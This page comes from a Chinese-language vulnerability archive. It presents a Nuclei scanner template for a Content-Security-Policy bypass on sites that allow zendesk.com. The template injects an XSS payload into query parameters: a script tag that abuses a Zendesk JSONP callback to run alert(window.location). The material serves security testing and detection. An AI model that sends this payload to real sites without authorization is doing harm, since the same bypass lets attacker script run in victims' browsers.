---
title: 'zendesk-support-csp-bypass: Content-Security-Policy Bypass - Zendesk Support'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Zendesk Support
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/zendesk-support-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/jPOcL32AgQEVi64bv-8_13Hb7Whl4C7gn1NK5mFWbZfVtvjh62Blg4EsFruwR64qUrcCgvhK_gfe4TOptrwRRyXGdht5icpJC9fRGEjrau4eggLjh6OYulc
references:
- https://developer.zendesk.com/documentation/zendesk-web-widget-sdks/sdks/web/csp/
- https://support.zendesk.com/hc/en-us/articles/5436016355738-Does-Zendesk-support-CSP-headers
- https://stackoverflow.com/questions/79779164/zendesk-nonce-not-working-for-csp-compliance
- https://community.zendesk.com/developer-18/zendesk-nonce-not-working-for-csp-compliance-21458
- https://community.zendesk.com/chat-messaging-13/web-widget-violates-csp-13293
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.cobalt.io/blog/csp-and-bypasses
- https://infosecwriteups.com/a-bug-hunters-guide-to-csp-bypasses-part-1-69b606fd2699
---

# zendesk-support-csp-bypass: Content-Security-Policy Bypass - Zendesk Support

> 数据来源：[BiuPoC](https://poc.biu.life/ti/jPOcL32AgQEVi64bv-8_13Hb7Whl4C7gn1NK5mFWbZfVtvjh62Blg4EsFruwR64qUrcCgvhK_gfe4TOptrwRRyXGdht5icpJC9fRGEjrau4eggLjh6OYulc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Zendesk Support
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: zendesk-support-csp-bypass

info:
  name: Content-Security-Policy Bypass - Zendesk Support
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,zendesk-support,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "zendesk.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: zendesk_support_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://support.zendesk.com/accounts/reminder?callback=alert(window.location)//"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "zendesk_support_csp_xss == true"
# digest: 4b0a00483046022100fd09d7f1a6f839a9afbd5922535c6f12a692035c0a732c52886324f7171e92d3022100efe3c75af0617089266066379838d717b42478ede0f30587b68859350e6751b5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_zendesk-support-csp-bypass-content-security-policy-bypass-zendesk-support.yaml`](../../pocs/2025/2025_zendesk-support-csp-bypass-content-security-policy-bypass-zendesk-support.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/zendesk-support-csp-bypass.yaml
- https://developer.zendesk.com/documentation/zendesk-web-widget-sdks/sdks/web/csp/
- https://support.zendesk.com/hc/en-us/articles/5436016355738-Does-Zendesk-support-CSP-headers
- https://stackoverflow.com/questions/79779164/zendesk-nonce-not-working-for-csp-compliance
- https://community.zendesk.com/developer-18/zendesk-nonce-not-working-for-csp-compliance-21458
- https://community.zendesk.com/chat-messaging-13/web-widget-violates-csp-13293
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.cobalt.io/blog/csp-and-bypasses
- https://infosecwriteups.com/a-bug-hunters-guide-to-csp-bypasses-part-1-69b606fd2699
